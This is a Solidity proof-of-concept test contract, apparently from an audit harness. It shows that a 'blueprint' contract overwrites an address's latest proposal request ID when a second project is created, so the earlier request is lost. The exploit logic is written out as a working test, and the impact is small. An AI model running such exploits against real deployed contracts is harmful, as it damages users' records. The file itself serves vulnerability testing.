// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_573_L04_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        bytes32 projA = keccak256("projectA");
        bytes32 projB = keccak256("projectB");

        vm.startPrank(attacker);
        bytes32 reqA = blueprint.createProjectIDAndProposalRequest(projA, "paramA", "urlA");
        bytes32 reqB = blueprint.createProjectIDAndProposalRequest(projB, "paramB", "urlB");
        vm.stopPrank();

        // Harmful outcome: latestProposalRequestID is overwritten by the newer project's
        // request, so the earlier project's requestID is no longer retrievable via the
        // latest-request accessor (loss of historical record).
        assertTrue(reqA != reqB, "requestIDs identical");
        assertEq(blueprint.getLatestProposalRequestID(attacker), reqB, "latest not overwritten");
        assertTrue(blueprint.getLatestProposalRequestID(attacker) != reqA, "earlier request still latest");
    }
}
